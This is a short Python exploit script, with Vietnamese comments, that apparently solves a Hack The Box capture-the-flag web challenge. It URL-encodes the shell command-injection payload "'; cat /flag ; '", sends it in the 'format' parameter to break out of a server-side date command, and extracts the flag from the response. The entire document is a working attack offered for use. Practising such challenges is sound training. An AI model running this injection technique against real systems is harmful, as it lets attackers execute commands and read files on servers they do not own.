import requests
import urllib.parse

target_url = "http://154.57.164.76:30340/"

def get_flag():
    # Payload để thoát khỏi lệnh date và đọc file flag
    # Sử dụng dấu nháy đơn để cân bằng với code của server
    payload = "'; cat /flag ; '"
    
    # URL encode payload
    encoded_payload = urllib.parse.quote(payload)
    
    full_url = f"{target_url}?format={encoded_payload}"
    
    print(f"[*] Sending payload: {payload}")
    
    try:
        response = requests.get(full_url)
        if response.status_code == 200:
            print("[+] Response:")
            print(response.text)
            
            if "HTB{" in response.text:
                start = response.text.find("HTB{")
                end = response.text.find("}", start) + 1
                print(f"\n[!] Flag: {response.text[start:end]}")
        else:
            print(f"[-] Lỗi server: {response.status_code}")
            
    except Exception as e:
        print(f"[-] Có lỗi xảy ra: {e}")

if __name__ == "__main__":
    get_flag()